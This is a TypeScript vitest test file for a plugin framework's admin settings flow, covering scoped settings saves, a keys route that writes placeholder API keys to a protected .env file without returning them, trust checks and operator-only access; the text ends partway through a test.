// FIX-3180: the app kit's admin flow, over HTTP as a Settings screen calls it. A plugin's settings
// save to the scope it is installed in, checked against its package.json → flowState.config, and read back through
// kitSettings as the plugin reads them. Keys go through a route of their own, which never answers a
// value and keeps none in the store. Only the folder's operator reaches any of it (FIX-3151's
// conditions (a)-(d); the key-write limits are ported from #6321's workstation-admin tests).
import { existsSync, mkdirSync, readdirSync, readFileSync, rmSync, statSync, symlinkSync, truncateSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, describe, expect, it, vi } from "vitest";
import { z } from "zod";
import { createClient, viewRef } from "@flow-state-dev/client";
import { createFlowState, createInProcessFetch, PrincipalResolutionError } from "@flow-state-dev/engine";
import { fillSlotsFromFiles, treeHash } from "@flow-state-dev/engine/folder";
import {
  APP_ADMIN_FLOW,
  APP_ADMIN_GUARDED_FLOW,
  APP_ADMIN_KEYS_PATH,
  APP_ADMIN_KEYS_VIEW,
  APP_ADMIN_DISCOVER_VIEW,
  APP_ADMIN_SETTINGS_VIEW,
  APP_PLUGIN_EXPORT_PATH,
  APP_PLUGIN_UPLOAD_PATH,
  APP_START_SECRET_HEADER,
} from "../src/admin/contract";
import { addPlugin, appAdmin, checkDraft, enablePlugin, grantTrust, kitSettings, packPlugin, readEnables, readKeys, resolveTrust, startSources } from "../src/host/index";
import { recordFailure } from "../src/host/server/last-failure";
import { trustedOnly } from "../src/kit/index";
import { useSandbox } from "./helpers";
import { useStubRegistry } from "./stub-registry";

// The atomic write, still run, unless a test arms `writeFault` to fail the write whose content it matches.
const writeFault = vi.hoisted(() => ({ when: undefined as ((content: string) => boolean) | undefined }));
vi.mock("@flow-state-dev/engine/host", async (importOriginal) => {
  const actual = await importOriginal<typeof import("@flow-state-dev/engine/host")>();
  return {
    ...actual,
    atomicWriteFile: vi.fn(async (...args: Parameters<typeof actual.atomicWriteFile>) => {
      if (writeFault.when?.(String(args[1])) === true) throw new Error("disk full");
      return actual.atomicWriteFile(...args);
    }),
  };
});

// The folder delete, still run, unless a test arms `rmFault` to fail the delete of a path ending in it.
const rmFault = vi.hoisted(() => ({ endsWith: undefined as string | undefined }));
vi.mock("node:fs/promises", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:fs/promises")>();
  return {
    ...actual,
    rm: vi.fn(async (...args: Parameters<typeof actual.rm>) => {
      if (rmFault.endsWith !== undefined && String(args[0]).endsWith(rmFault.endsWith)) throw Object.assign(new Error("EACCES: permission denied"), { code: "EACCES" });
      return actual.rm(...args);
    }),
  };
});

const box = useSandbox();
const cleanups: Array<() => Promise<void>> = [];
afterEach(async () => {
  writeFault.when = undefined;
  rmFault.endsWith = undefined;
  for (const cleanup of cleanups.splice(0).reverse()) await cleanup();
});

const OPERATOR = "operator";
const KEY = "APP_ADMIN_TEST_KEY";

/** A package.json → flowState.config with every kind the page draws, and one it can't. */
const CONFIG = {
  type: "object",
  properties: {
    greeting: { type: "string" },
    tone: { type: "string", enum: ["warm", "dry"] },
    retries: { type: "integer", minimum: 0 },
    limits: { type: "object", properties: { perHour: { type: "number" }, burst: { type: "number" } } },
    tags: { type: "array", items: { type: "string" } },
    setup: { type: "string", "x-fsd-trustedOnly": true },
  },
  additionalProperties: false,
};

/** The plugin's own reader: its zod config, at `plugins.<name>`. */
const pluginKit = (name: string) => ({
  kitName: name,
  configSchema: z.object({
    greeting: z.string().optional(),
    tone: z.enum(["warm", "dry"]).optional(),
    retries: z.number().int().optional(),
    limits: z.object({ perHour: z.number().optional(), burst: z.number().optional() }).optional(),
    tags: z.array(z.string()).optional(),
    setup: z.string().optional(),
  }),
});

/** Put plugin `name` in `scopePath`'s `plugins/`, and enable it there unless `enable` is false. */
async function installPlugin(scopePath: string, name: string, enable = true): Promise<void> {
  box.plant(join(scopePath, "plugins", name), { "package.json": JSON.stringify({ name, version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: { config: CONFIG } }) });
  // Setup only: the enable a trusted folder's `add` records. The admin flow reads it; it never writes one.
  const scope = scopePath === folderScope() ? "folder" : "user";
  if (enable) await enablePlugin({ workingRoot: box.root, trust: { trusted: true } }, scope, name, await treeHash(join(scopePath, "plugins", name)));
}

/** The app's own kit: `setup` marked trustedOnly, as a host command is. */
const appKit = { kitName: "note-app", configSchema: z.object({ title: z.string().min(1).optional(), labels: z.array(z.string()).optional(), setup: trustedOnly(z.string()).optional() }).strict() };

/** The start secret the tests' host was handed, as `start` hands it to the admin flow. */
const SECRET = "the-start-secret";

async function open({ trusted = true, restart, dataRoot, workingRoot = box.root, defaultResolver = false, startSecret = SECRET, gitSources, live, onApplied, signsIn, offers }: { trusted?: boolean; restart?: () => void; dataRoot?: string; workingRoot?: string; defaultResolver?: boolean; startSecret?: string | null; gitSources?: boolean; live?: NonNullable<Parameters<typeof appAdmin>[0]["live"]>; onApplied?: (folder: string, text: string) => void; signsIn?: boolean; offers?: string } = {}) {
  box.plant(workingRoot, { ".flow-state/settings.json": "{}\n" });
  if (trusted) await grantTrust(workingRoot, []);
  const admin = appAdmin({ app: "note-app", workingRoot, operator: OPERATOR, keys: [KEY], kit: appKit, ...(restart === undefined ? {} : { restart }), ...(dataRoot === undefined ? {} : { dataRoot }), ...(startSecret === null ? {} : { startSecret }), ...(gitSources === undefined ? {} : { gitSources }), ...(live === undefined ? {} : { live }), ...(onApplied === undefined ? {} : { onApplied }), ...(signsIn === undefined ? {} : { signsIn }), ...(offers === undefined ? {} : { pluginUpdates: { folder: offers, updated: new Map(), failed: new Map() } }) });
  const state = createFlowState({
    flows: [...admin.flows],
    adapters: [admin.adapter],
    // A host on the framework's development default names nobody: the body's userId is the caller.
    ...(defaultResolver
      ? {}
      : {
          resolvePrincipal: ({ request }: { request?: Request }) => {
            const who = request?.headers.get("x-user");
            if (who === undefined || who === null) throw new PrincipalResolutionError("Sign in.", { status: 401 });
            return { userId: who, orgId: request?.headers.get("x-org") ?? "test-org" };
          },
        }),
  });
  cleanups.push(() => state.dispose());
  const inProcess = createInProcessFetch(state as never) as unknown as typeof fetch;
  const as = (userId: string, { secret = SECRET, org, tenant }: { secret?: string | null; org?: string; tenant?: string } = {}) => {
    const fetcher = ((input, init) => {
      const headers = new Headers(init?.headers);
      headers.set("x-user", userId);
      if (secret !== null) headers.set(APP_START_SECRET_HEADER, secret);
      if (org !== undefined) headers.set("x-org", org);
      if (tenant !== undefined) headers.set("x-tenant-id", tenant);
      return inProcess(input, { ...init, headers });
    }) as typeof fetch;
    const client = createClient({ userId, baseUrl: "", fetcher });
    const flow = client.flow(APP_ADMIN_FLOW);
    const guarded = client.flow(APP_ADMIN_GUARDED_FLOW);
    return {
      plugins: async () => (await client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_SETTINGS_VIEW))).value as { app: { key: string; user: unknown; folder: unknown } | null; plugins: Array<Record<string, unknown>>; changed: boolean; canRestart: boolean; lastFailure: { message: string; at: string } | null; folderSettingsFile: string; canStageGit: boolean; folderTrusted: boolean },
      keys: async () => (await client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_KEYS_VIEW))).value as { keys: Array<{ name: string; from: string | null; ending: string | null }>; keyFile: string | null },
      send: async (action: string, input: unknown) => {
        const { id: sessionId } = await flow.createSession();
        return (await (await flow.send(action as never, input as never, { sessionId })).result()) as { status: string; output?: { needsInit?: boolean }; error?: { message: string } };
      },
      /** An action of the guarded flow (restart, the plugin actions); a refusal before it runs answers `failed` with the reason. */
      change: async (action: string, input: unknown): Promise<{ status: string; output?: Record<string, unknown>; error?: { message: string } }> => {
        try {
          const { id: sessionId } = await guarded.createSession();
          return (await (await guarded.send(action as never, input as never, { sessionId })).result()) as { status: string; output?: Record<string, unknown>; error?: { message: string } };
        } catch (error) {
          // The resolver's refusal: its status and its words, as the page gets them.
          const body = (error as { body?: { message?: string; error?: { message?: string } } }).body;
          return { status: "refused", error: { message: `${(error as Error).message} ${body?.message ?? body?.error?.message ?? JSON.stringify(body)}` } };
        }
      },
      setKeys: (body: unknown, init: RequestInit = {}) =>
        fetcher(APP_ADMIN_KEYS_PATH, { method: "POST", body: JSON.stringify(body), ...init, headers: { "content-type": "application/json", ...init.headers } }),
      viewFails: () => client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_SETTINGS_VIEW)),
      discovers: async () => (await client.view(viewRef(APP_ADMIN_FLOW, APP_ADMIN_DISCOVER_VIEW))).value as { plugins: { name: string }[] },
      upload: (bytes: Uint8Array, name = "release-notes-1.0.0.fsd-plugin", headers: Record<string, string> = {}) =>
        fetcher(`${APP_PLUGIN_UPLOAD_PATH}?name=${encodeURIComponent(name)}`, { method: "POST", body: bytes as unknown as BodyInit, headers: { "content-type": "application/octet-stream", ...headers } }),
      exported: (scope: string, name: string, headers: Record<string, string> = {}) => fetcher(`${APP_PLUGIN_EXPORT_PATH}?scope=${scope}&name=${encodeURIComponent(name)}`, { headers }),
    };
  };
  return { as, inProcess };
}

/** A checkout's own `plugins/` with one plugin in it, `notes`. */
function offersNotes(): string {
  const folder = join(box.home, "checkout", "plugins");
  box.plant(join(folder, "notes"), { "package.json": JSON.stringify({ name: "notes", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState: {} }) });
  return folder;
}

const folderScope = () => join(box.root, ".flow-state");
const userScope = () => join(box.home, ".flow-state");
const folderSettings = () => join(folderScope(), "settings.json");
const userSettings = () => join(userScope(), "settings.json");

describe("a plugin's settings, saved by the operator", () => {
  it("lands in its install scope, nested values included, and is what the plugin's own reader returns", async () => {
    await installPlugin(folderScope(), "team-plugin");
    await installPlugin(userScope(), "my-plugin");
    const { as } = await open();
    const op = as(OPERATOR);

    const listed = (await op.plugins()).plugins;
    expect(listed.map((p) => [p.name, p.scope, p.state])).toEqual([
      ["my-plugin", "user", "ready"],
      ["team-plugin", "folder", "ready"],
    ]);
    expect(listed[1]!.config).toEqual(CONFIG);

    const value = { greeting: "hi", tone: "dry", retries: 3, limits: { perHour: 10, burst: 2 }, tags: ["a", "b"] };
    expect((await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value })).status).toBe("completed");
    expect(JSON.parse(readFileSync(folderSettings(), "utf8")).plugins["team-plugin"]).toEqual(value);
    const trust = await resolveTrust(box.root, []);
    expect(await kitSettings(pluginKit("team-plugin"), { key: "plugins.team-plugin" }).read({ workingRoot: box.root, trust })).toEqual(value);

    // D2: a user plugin's values are the user's own file.
    expect((await op.send("saveSettings", { plugin: "my-plugin", scope: "user", value: { setup: "make" } })).status).toBe("completed");
    expect(JSON.parse(readFileSync(userSettings(), "utf8")).plugins["my-plugin"]).toEqual({ setup: "make" });
    expect(JSON.parse(readFileSync(folderSettings(), "utf8")).plugins["my-plugin"]).toBeUndefined();

    const after = await op.plugins();
    expect(after.plugins.find((p) => p.name === "team-plugin")!.value).toEqual(value);
    expect(after.changed).toBe(true);
  });

  it("refuses a value the plugin's config refuses, and a plugin saved to a scope it isn't installed in, writing nothing", async () => {
    await installPlugin(folderScope(), "team-plugin");
    const { as } = await open();
    const op = as(OPERATOR);
    const before = readFileSync(folderSettings(), "utf8");
    const bad = await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value: { retries: "three", limits: { perHour: "x" } } });
    expect(bad.status).toBe("failed");
    expect(bad.error?.message).toContain("plugins.team-plugin.retries");
    expect(bad.error?.message).toContain("plugins.team-plugin.limits.perHour");
    const extra = await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value: { nope: 1 } });
    expect(extra.status).toBe("failed");
    const wrongScope = await op.send("saveSettings", { plugin: "team-plugin", scope: "user", value: {} });
    expect(wrongScope.error?.message).toContain('No plugin "team-plugin" is installed in the user scope');
    expect(readFileSync(folderSettings(), "utf8")).toBe(before);
  });

  it("lists a folder's plugins as untrusted on a folder nobody trusted, reading nothing in them, and saves none", async () => {
    await installPlugin(folderScope(), "team-plugin", false);
    // An untrusted folder's plugins/ is never read: a broken manifest there changes nothing.
    box.plant(folderScope(), { "plugins/team-plugin/package.json": "not json" });
    const { as } = await open({ trusted: false });
    const op = as(OPERATOR);
    const [listed] = (await op.plugins()).plugins;
    expect(listed).toMatchObject({ name: "team-plugin", scope: "folder", state: "untrusted", config: null, value: null });
    const saved = await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value: {} });
    expect(saved.status).toBe("failed");
    expect(readFileSync(folderSettings(), "utf8")).toBe("{}\n");
  });

  it("lists a plugin whose files aren't the ones enabled as refused, without its config", async () => {
    await installPlugin(folderScope(), "team-plugin");
    box.plant(folderScope(), { "plugins/team-plugin/extra.md": "changed since it was enabled" });
    const { as } = await open();
    const [listed] = (await as(OPERATOR).plugins()).plugins;
    expect(listed).toMatchObject({ state: "refused", problem: expect.stringContaining("its files changed since it was added"), config: null });
  });
});

// FIX-3214: the list and the app's start give one answer per plugin, from the shared walk's gate.
describe("the plugin list, through the start's gate", () => {
  /** What the app's start walks: the sources a host builds for a trusted folder, as workstation's start does. */
  // The start's own sources (`startSources`, what the Workstation start walks), so a change to them reaches both sides.
  async function startsRefusal(): Promise<{ notEnabled: Array<{ name: string; reason: string }>; problems: string[] }> {
    const filled = await fillSlotsFromFiles({}, startSources({ workingRoot: box.root, trust: await resolveTrust(box.root, []) }));
    return { notEnabled: [...filled.report.notEnabled], problems: [...filled.problems] };
  }

  it("lists a plugin the start refuses as refused, with the start's reason, and saves nothing to it", async () => {
    // The issue's reproduction: folder `renamed`, its package.json names `other`, for >=9.0.0, enabled at its tree hash.
    const dir = join(folderScope(), "plugins", "renamed");
    box.plant(dir, { "package.json": JSON.stringify({ name: "other", version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=9.0.0" }, flowState: { config: CONFIG } }) });
    const { as } = await open();
    await enablePlugin({ workingRoot: box.root, trust: { trusted: true } }, "folder", "renamed", await treeHash(dir));
    const start = await startsRefusal();
    expect(start.notEnabled).toEqual([expect.objectContaining({ name: "renamed", reason: expect.stringContaining("not compatible") })]);

    const op = as(OPERATOR);
    const listed = (await op.plugins()).plugins;
    expect(listed).toEqual([expect.objectContaining({ name: "renamed", scope: "folder", state: "refused", problem: start.notEnabled[0]!.reason, config: null })]);
    const saved = await op.send("saveSettings", { plugin: "renamed", scope: "folder", value: { greeting: "hi" } });
    expect(saved.status).toBe("failed");
    expect(readFileSync(folderSettings(), "utf8")).toBe("{}\n");
  });

  it("lists a folder whose name no plugin can have as refused, by that name, as the start refuses it", async () => {
    await installPlugin(folderScope(), "team-plugin");
    mkdirSync(join(folderScope(), "plugins", "Bad Name"));
    const { as } = await open();
    const start = await startsRefusal();
    expect(start.notEnabled).toEqual([expect.objectContaining({ name: "Bad Name" })]);

    const listed = (await as(OPERATOR).plugins()).plugins;
    expect(listed.map((entry) => [entry.name, entry.state, entry.problem])).toEqual([
      ["Bad Name", "refused", start.notEnabled[0]!.reason],
      ["team-plugin", "ready", null],
    ]);
  });

  it("lists an enabled plugin whose files don't read as unreadable, with the problem the start fails on", async () => {
    // A link inside an enabled plugin: the start fails on it, so Settings must still show the plugin, not drop it.
    await installPlugin(folderScope(), "team-plugin");
    const dir = join(folderScope(), "plugins", "team-plugin");
    symlinkSync(join(dir, "package.json"), join(dir, "linked.json"));
    const { as } = await open();
    const start = await startsRefusal();
    const failure = start.problems.find((problem) => problem.startsWith('plugin "team-plugin"'));
    expect(failure).toBeDefined();

    const listed = (await as(OPERATOR).plugins()).plugins;
    expect(listed.map((entry) => [entry.name, entry.state, entry.problem])).toEqual([["team-plugin", "unreadable", failure]]);
  });
});

describe("the app's own settings, saved by the operator", () => {
  it("writes the app kit's key through the same action, validated by its config, and never grants trust", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.send("saveSettings", { scope: "folder", value: { title: "Notes" } })).output?.needsInit).toBe(false);
    expect(JSON.parse(readFileSync(folderSettings(), "utf8"))["note-app"]).toEqual({ title: "Notes" });
    expect((await op.plugins()).app).toEqual({ key: "note-app", user: null, folder: { title: "Notes" } });
    const bad = await op.send("saveSettings", { scope: "folder", value: { title: "" } });
    expect(bad.status).toBe("failed");
    expect(bad.error?.message).toContain('"note-app.title"');
    // A field that runs on this machine, saved to the folder: the save says init must confirm it, and confirms nothing itself.
    const hashBefore = readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8");
    expect((await op.send("saveSettings", { scope: "folder", value: { title: "Notes", setup: "make" } })).output?.needsInit).toBe(true);
    expect(readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8")).toBe(hashBefore);
    const trust = await resolveTrust(box.root, [appKit]);
    expect(await kitSettings(appKit).read({ workingRoot: box.root, trust })).toEqual({ title: "Notes" });
    // In the user's own file it applies as saved.
    expect((await op.send("saveSettings", { scope: "user", value: { setup: "make" } })).output?.needsInit).toBe(false);
  });

  it("says a plugin's trustedOnly field saved to the folder needs init", async () => {
    await installPlugin(folderScope(), "team-plugin");
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value: { greeting: "hi" } })).output?.needsInit).toBe(false);
    expect((await op.send("saveSettings", { plugin: "team-plugin", scope: "folder", value: { setup: "make" } })).output?.needsInit).toBe(true);
  });
});

describe("what the settings view says about the server", () => {
  it("shows the last failed start until it is cleared", async () => {
    const dataRoot = join(box.root, ".flow-state", "data", "note-app");
    recordFailure(dataRoot, "settings.json: \"note-app.title\": too short");
    const { as } = await open({ dataRoot });
    const op = as(OPERATOR);
    expect((await op.plugins()).lastFailure).toMatchObject({ message: expect.stringContaining("too short") });
    expect((await op.send("clearFailure", {})).status).toBe("completed");
    expect((await op.plugins()).lastFailure).toBeNull();
  });

  it("says changed once a settings file is edited by hand after start, not before", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.plugins()).changed).toBe(false);
    await new Promise((resolve) => setTimeout(resolve, 20));
    box.plant(box.root, { ".flow-state/settings.json": '{ "note-app": { "title": "by hand" } }\n' });
    expect((await op.plugins()).changed).toBe(true);
  });

  it("applies a setting the app takes live as it is saved, asking for no restart, and still asks for one for any other", async () => {
    const applied: unknown[] = [];
    const { as } = await open({ live: { settings: ["labels"], apply: (saved) => applied.push(saved) } });
    const op = as(OPERATOR);
    const save = (value: Record<string, unknown>) => op.change("saveSettings", { scope: "folder", value });

    expect((await save({ labels: ["a"] })).status).toBe("completed");
    expect(applied).toEqual([{ labels: ["a"] }]);
    expect((await op.plugins()).changed).toBe(false);

    // Beside another setting it isn't applied alone: the server would run on half a save.
    await save({ labels: ["a", "b"], title: "Notes" });
    expect(applied).toHaveLength(1);
    expect((await op.plugins()).changed).toBe(true);
    // Sent again after a lost answer, it still waits as a whole.
    await save({ labels: ["a", "b"], title: "Notes" });
    expect(applied).toHaveLength(1);
    expect((await op.plugins()).changed).toBe(true);
    // A live save doesn't call off the restart the other setting waits for.
    await save({ labels: ["c"], title: "Notes" });
    expect(applied.at(-1)).toEqual({ labels: ["c"], title: "Notes" });
    expect((await op.plugins()).changed).toBe(true);
  });

  // The restart parent goes back to this text when a later restart fails, so it must never hold a change no server has run on.
  it("reports the settings file it runs on after a live save, and not while another change in it waits for a restart", async () => {
    const ran: [string, unknown][] = [];
    const { as } = await open({ live: { settings: ["labels"], apply: () => {} }, onApplied: (folder, text) => ran.push([folder, JSON.parse(text)]) });
    const save = (value: Record<string, unknown>) => as(OPERATOR).change("saveSettings", { scope: "folder", value });
    await save({ labels: ["a"] });
    expect(ran).toEqual([[join(box.root, ".flow-state"), { "note-app": { labels: ["a"] } }]]);
    await save({ labels: ["a"], title: "Notes" });
    await save({ labels: ["b"], title: "Notes" });
    expect(ran).toHaveLength(1);
  });

  it("keeps waiting for a restart after a live save when the file was edited by hand before it", async () => {
    const { as } = await open({ live: { settings: ["labels"], apply: () => {} } });
    const op = as(OPERATOR);
    box.plant(box.root, { ".flow-state/settings.json": '{ "note-app": { "title": "by hand" } }\n' });
    await op.change("saveSettings", { scope: "folder", value: { title: "by hand", labels: ["a"] } });
    expect((await op.plugins()).changed).toBe(true);
  });

  it("keeps waiting for a restart when the live change fails to apply, or another setting is written during the save", async () => {
    const failing = (await open({ live: { settings: ["labels"], apply: () => { throw new Error("no"); } } })).as(OPERATOR);
    expect((await failing.change("saveSettings", { scope: "folder", value: { labels: ["a"] } })).status).toBe("failed");
    expect((await failing.plugins()).changed).toBe(true);

    const file = join(box.root, ".flow-state/settings.json");
    const meanwhile = () => writeFileSync(file, JSON.stringify({ ...JSON.parse(readFileSync(file, "utf8")), "plugins.other": { greeting: "hi" } }));
    const op = (await open({ live: { settings: ["labels"], apply: meanwhile } })).as(OPERATOR);
    expect((await op.change("saveSettings", { scope: "folder", value: { labels: ["b"] } })).status).toBe("completed");
    expect((await op.plugins()).changed).toBe(true);
  });

  it("applies nothing live from a save without the start secret: it waits for a restart, or on the guarded flow is refused", async () => {
    const applied: unknown[] = [];
    const { as } = await open({ signsIn: true, live: { settings: ["labels"], apply: (saved) => applied.push(saved) } });
    const input = { scope: "folder", value: { labels: ["a"] } };
    expect((await as(OPERATOR, { secret: null }).change("saveSettings", input)).status).toBe("refused");
    expect((await as(OPERATOR).plugins()).changed).toBe(false);

    expect((await as(OPERATOR, { secret: null }).send("saveSettings", input)).status).toBe("completed");
    expect((await as(OPERATOR).plugins()).app?.folder).toEqual({ labels: ["a"] });
    expect((await as(OPERATOR).plugins()).changed).toBe(true);
    expect(applied).toEqual([]);
  });

  it("applies nothing live on a host whose resolver takes the caller's word for who they are", async () => {
    const applied: unknown[] = [];
    const { as } = await open({ defaultResolver: true, live: { settings: ["labels"], apply: (saved) => applied.push(saved) } });
    expect((await as(OPERATOR).change("saveSettings", { scope: "folder", value: { labels: ["a"] } })).status).toBe("refused");
    expect(applied).toEqual([]);
  });

  // Keys are per install: ~/.flow-state/.env is read for no key, so editing it changes nothing a restart applies.
  it("says changed when the install's key file is edited by hand, and not for ~/.flow-state/.env", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    await new Promise((resolve) => setTimeout(resolve, 20));
    box.plant(box.home, { ".flow-state/.env": "OPENAI_API_KEY=sk-home\n" });
    expect((await op.plugins()).changed).toBe(false);
    box.plant(box.root, { ".flow-state/.env": "OPENAI_API_KEY=sk-install\n" });
    expect((await op.plugins()).changed).toBe(true);
  });
});

// A page can't join these paths itself: the `.flow-state` names live server side only (FIX-3165 ER-1).
describe("where the views say things are saved", () => {
  it("names the folder's settings file and the key file, the files saves write", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.plugins()).folderSettingsFile).toBe(folderSettings());
    expect((await op.keys()).keyFile).toBe(join(folderScope(), ".env"));
  });
});

describe("the keys route", () => {
  it("sets a key in the install's .env at 0600 and the view says where from, never sending a value back", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.setKeys({ keys: { [KEY]: "sk-secret 'quoted'" } })).status).toBe(200);
    const file = join(folderScope(), ".env");
    expect(existsSync(join(userScope(), ".env"))).toBe(false);
    expect(readFileSync(file, "utf8")).toContain(`${KEY}=sk-secret 'quoted'\n`);
    expect(statSync(file).mode & 0o777).toBe(0o600);
    const view = await op.keys();
    expect(view.keys.find((k) => k.name === KEY)).toEqual({ name: KEY, from: "folder", ending: "ted'" });
    expect(JSON.stringify(view)).not.toContain("sk-secret");
    // Four characters of a short key would be most of it.
    expect((await op.setKeys({ keys: { [KEY]: "sk-tiny" } })).status).toBe(200);
    expect((await op.keys()).keys.find((k) => k.name === KEY)?.ending).toBeNull();
    expect(JSON.stringify(await op.plugins())).not.toContain("sk-secret");
    expect((await op.setKeys({ keys: { [KEY]: null } })).status).toBe(200);
    expect(readFileSync(file, "utf8")).not.toContain(KEY);
  });

  it("refuses a name off the allowlist, a value over 4096 bytes, one that doesn't read back, a cross-site and a non-JSON request, writing nothing", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    const file = join(folderScope(), ".env");
    const refused = await op.setKeys({ keys: { HOME: "/" } });
    expect(refused.status).toBe(400);
    expect(((await refused.json()) as { message: string }).message).toContain("HOME");
    expect((await op.setKeys({ keys: { [KEY]: "x".repeat(4096) } })).status).toBe(200);
    expect((await op.setKeys({ keys: { [KEY]: "x".repeat(4097) } })).status).toBe(400);
    expect((await op.setKeys({ keys: { [KEY]: "é".repeat(2049) } })).status).toBe(400);
    const kept = readFileSync(file, "utf8");
    // A batch with one value that wouldn't read back writes none of it.
    const roundTrip = await op.setKeys({ keys: { OPENAI_API_KEY: "sk-fine", [KEY]: "has # a comment" } });
    expect(roundTrip.status).toBe(400);
    expect(((await roundTrip.json()) as { message: string }).message).toContain("doesn't read back");
    expect((await op.setKeys({ keys: { [KEY]: "sk-elsewhere" } }, { headers: { "sec-fetch-site": "cross-site" } })).status).toBe(403);
    expect((await op.setKeys({ keys: { [KEY]: "sk-text" } }, { headers: { "content-type": "text/plain" } })).status).toBe(415);
    expect(readFileSync(file, "utf8")).toBe(kept);
  });

  // FIX-3239: a batch is saved in one write, so a write that fails leaves the file as it was.
  it("saves a batch whole or not at all: when the write carrying the second key fails, no key from it lands", async () => {
    const { as } = await open();
    const op = as(OPERATOR);
    expect((await op.setKeys({ keys: { [KEY]: "sk-before" } })).status).toBe(200);
    const file = join(folderScope(), ".env");
    const kept = readFileSync(file, "utf8");
    writeFault.when = (content) => content.includes("OPENAI_API_KEY=sk-second");
    const answer = await op.setKeys({ keys: { [KEY]: "sk-first", OPENAI_API_KEY: "sk-second" } });
    expect(answer.status).toBe(400);
    expect(((await answer.json()) as { message: string }).message).toContain("disk full");
    expect(readFileSync(file, "utf8")).toBe(kept);
  });

  it("answers an empty batch with a no-op, even for an app opened on the home folder, which holds no keys", async () => {
    const { as } = await open({ workingRoot: box.home });
    expect((await as(OPERATOR).setKeys({ keys: {} })).status).toBe(200);
    expect(existsSync(join(box.home, ".flow-state/.env"))).toBe(false);
  });

  it("refuses a key on an install nobody trusted, naming the app's init --trust, writing nothing", async () => {
    const { as } = await open({ trusted: false });
    for (const body of [{ keys: { [KEY]: "sk-folder" } }, { scope: "folder", keys: { [KEY]: "sk-folder" } }]) {
      const answer = await as(OPERATOR).setKeys(body);
      expect(answer.status).toBe(400);
      const { message } = (await answer.json()) as { message: string };
      expect(message).toContain("not a trusted folder");
      expect(message).toContain("note-app init --trust");
    }
    expect(existsSync(join(folderScope(), ".env"))).toBe(false);
    expect(existsSync(join(userScope(), ".env"))).toBe(false);
  });

  // The screen offers Remove for a "folder" key, and a removal edits only the install's .env: so a key
  // only fsdev's .env.local walk-up holds must never be labelled "folder" (the view reads no walk-up).
  it("never labels a key only a .env.local holds as the install's", async () => {
    box.plant(box.root, { ".env.local": `${KEY}=from-walk-up\n` });
    const { as } = await open();
    expect((await as(OPERATOR).keys()).keys.find((k) => k.name === KEY)).toEqual({ name: KEY, from: null, ending: null });
  });

  // Keys are per install (the owner's decision, 2026-12-13): the user scope takes no key, on any host.
  it("refuses a key aimed at the user scope by name, writing nothing", async () => {
    const { as } = await open();
    const answer = await as(OPERATOR).setKeys({ scope: "user", keys: { [KEY]: "sk-mine" } });
    expect(answer.status).toBe(400);
    expect(((await answer.json()) as { message: string }).message).toContain("keys are per install");
    expect(existsSync(join(userScope(), ".env"))).toBe(false);
    expect(existsSync(join(folderScope(), ".env"))).toBe(false);
  });

  it("refuses a signed-out caller with the sign-in's status, before a malformed tenant header", async () => {
    const { inProcess } = await open();
    const signedOutBadTenant = await inProcess(APP_ADMIN_KEYS_PATH, { method: "POST", headers: { "content-type": "application/json", "x-tenant-id": "bad:tenant" }, body: JSON.stringify({ keys: { [KEY]: "sk" } }) });
    expect(signedOutBadTenant.status).toBe(401);
    const answer = await inProcess(APP_ADMIN_KEYS_PATH, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ keys: { [KEY]: "sk-signed-out" } }) });
    expect(answer.status).toBe(401);
  });
});

describe("saves at the same time", () => {
  it("keeps both of two plugins' saves to one folder and both of two key writes", async () => {
    await installPlugin(folderScope(), "one");
    await installPlugin(folderScope(), "two");
    const { as } = await open();
    const op = as(OPERATOR);
    const [a, b] = await Promise.all([
      op.send("saveSettings", { plugin: "one", scope: "folder", value: { greeting: "one" } }),
      op.send("saveSettings", { plugin: "two", scope: "folder", value: { greeting: "two" } }),
    ]);
    expect([a.status, b.status]).toEqual(["completed", "completed"]);
    expect(JSON.parse(readFileSync(folderSettings(), "utf8")).plugins).toEqual({ one: { greeting: "one" }, two: { greeting: "two" } });
    await Promise.all([op.setKeys({ keys: { [KEY]: "sk-one" } }), op.setKeys({ keys: { OPENAI_API_KEY: "sk-two" } })]);
    const keys = readFileSync(join(folderScope(), ".env"), "utf8");
    expect(keys).toMatch(new RegExp(`^${KEY}=sk-one$`, "m"));
    expect(keys).toMatch(/^OPENAI_API_KEY=sk-two$/m);
  });
});

// A verified identity alone is not enough: anyone the host signs in who isn't the operator reads
// nothing and changes nothing, not a plugin's settings, not a key, not a restart.
describe("a signed-in caller who isn't the operator", () => {
  it("is refused every view, every action and the keys route, and nothing is written", async () => {
    await installPlugin(folderScope(), "team-plugin");
    let restarted = 0;
    const { as } = await open({ restart: () => (restarted += 1), offers: offersNotes() });
    expect((await as(OPERATOR).plugins()).canRestart).toBe(true);
    expect((await as(OPERATOR).discovers()).plugins.map((plugin) => plugin.name)).toEqual(["notes"]);
    const settingsBefore = readFileSync(folderSettings(), "utf8");

    const bob = as("bob");
    await expect(bob.viewFails()).rejects.toThrow();
    await expect(bob.discovers()).rejects.toThrow();
    for (const [action, input] of [["saveSettings", { plugin: "team-plugin", scope: "folder", value: { greeting: "bob" } }], ["clearFailure", {}]] as const) {
      const result = await bob.send(action, input);
      expect(result.status, action).toBe("failed");
      expect(result.error?.message, action).toContain("Only this folder's operator");
    }
    const restart = await bob.change("restart", {});
